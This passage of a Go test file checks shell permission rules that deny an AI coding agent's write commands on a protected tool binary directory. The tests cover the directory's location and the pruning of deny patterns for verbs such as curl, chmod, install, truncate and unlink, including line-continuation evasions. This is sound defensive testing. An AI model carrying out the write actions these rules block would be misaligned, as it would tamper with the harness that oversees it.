		if got := openCodePatternAction(pm, cmd); got != openCodeDeny {
			t.Errorf("shell %q resolves to %q; the recorded over-deny changed", cmd, got)
		}
	}
}

// TestOpenCodeBinDirIgnoresDiscoveryCascade pins the #3613 Part A decision:
// the protected bin dir is the running binary's directory, never a rung of
// the skills' discovery cascade (per-user shim, NIGHTGAUGE_BIN, PATH).
func TestOpenCodeBinDirIgnoresDiscoveryCascade(t *testing.T) {
	plant := func(dir string) string {
		t.Helper()
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
		bin := filepath.Join(dir, "nightgauge")
		if err := os.WriteFile(bin, []byte("#!/bin/sh\n"), 0o755); err != nil {
			t.Fatal(err)
		}
		return dir
	}
	home := t.TempDir()
	shimDir := plant(filepath.Join(home, ".nightgauge", "bin"))
	envDir := plant(t.TempDir())
	pathDir := plant(t.TempDir())
	t.Setenv("HOME", home)
	t.Setenv("NIGHTGAUGE_BIN", filepath.Join(envDir, "nightgauge"))
	t.Setenv("PATH", pathDir+string(os.PathListSeparator)+os.Getenv("PATH"))

	self, err := os.Executable()
	if err != nil {
		t.Fatalf("os.Executable: %v", err)
	}
	got := OpenCodeBinDir()
	for name, dir := range map[string]string{"shim": shimDir, "NIGHTGAUGE_BIN": envDir, "PATH": pathDir} {
		if got == dir {
			t.Errorf("OpenCodeBinDir() = %q, the %s rung's dir; it must not run a discovery cascade", got, name)
		}
	}
	if want := filepath.Dir(self); got != want {
		t.Errorf("OpenCodeBinDir() = %q, want the running binary's dir %q", got, want)
	}
}

// TestOpenCodeContinuationPrefixesSubsumed proves the #4171 pruning removes
// only continuation-prefix denies a retained shorter suffix already covers.
func TestOpenCodeContinuationPrefixesSubsumed(t *testing.T) {
	binDir := filepath.Join(t.TempDir(), "bin")
	got := map[string]bool{}
	for _, p := range openCodeShellBinDirDenyPatterns(binDir, "") {
		got[p] = true
	}
	pm := openCodePermissionMap(RunOptions{AllowedTools: []string{"Bash"}}, binDir, "").Shell
	var retained, removed []string
	seen := map[string]bool{}
	for _, verb := range openCodeShellBinDirWriteVerbs {
		for i := 1; i < len(verb); i++ {
			pre := verb[:i]
			if seen[pre] {
				continue
			}
			seen[pre] = true
			if got["*"+pre+openCodeShellContinuation] {
				retained = append(retained, pre)
			} else {
				removed = append(removed, pre)
			}
		}
	}
	// Every line a removed pattern denied is still denied by the emitted config.
	for _, pre := range removed {
		for _, line := range []string{pre + "\\", "echo " + pre + "\\"} {
			if a := openCodePatternAction(pm, line); a != openCodeDeny {
				t.Errorf("removed prefix %q: line %q resolves to %q, want deny", pre, line, a)
			}
		}
	}
	sort.Strings(removed)
	want := []string{"chm", "cu", "cur", "inst", "instal", "tr", "tru", "trun",
		"trunc", "truncat", "unl", "unli", "unlin"}
	if !slices.Equal(removed, want) {
		t.Errorf("removed prefixes = %v, want %v", removed, want)
	}
	// No retained pattern is made redundant by another retained pattern.
	for _, x := range retained {
		for _, y := range retained {
			if x != y && openCodeGlobMatch(x+"\\", "*"+y+openCodeShellContinuation) {
				t.Errorf("retained %q is redundant: %q also denies %q", "*"+x+"\\", "*"+y+"\\", x+"\\")
			}
		}
	}
}

func TestOpenCodeContinuationPrefixes(t *testing.T) {
	cases := []struct {
		name  string
		verbs []string
		want  []string
	}{
		{"nil", nil, nil},
		{"single-letter verb", []string{"x"}, nil},
		{"duplicates and order", []string{"ab", "ab", "cd"}, []string{"a", "c"}},
		// "ab" is subsumed by "b"; "xab" by "ab" and "b" alike.
		{"transitive", []string{"bq", "abq", "xabq"}, []string{"b", "a", "x"}},
	}
	for _, tc := range cases {
		if got := openCodeContinuationPrefixes(tc.verbs); !slices.Equal(got, tc.want) {
			t.Errorf("%s: openCodeContinuationPrefixes(%v) = %v, want %v", tc.name, tc.verbs, got, tc.want)
		}
	}
}
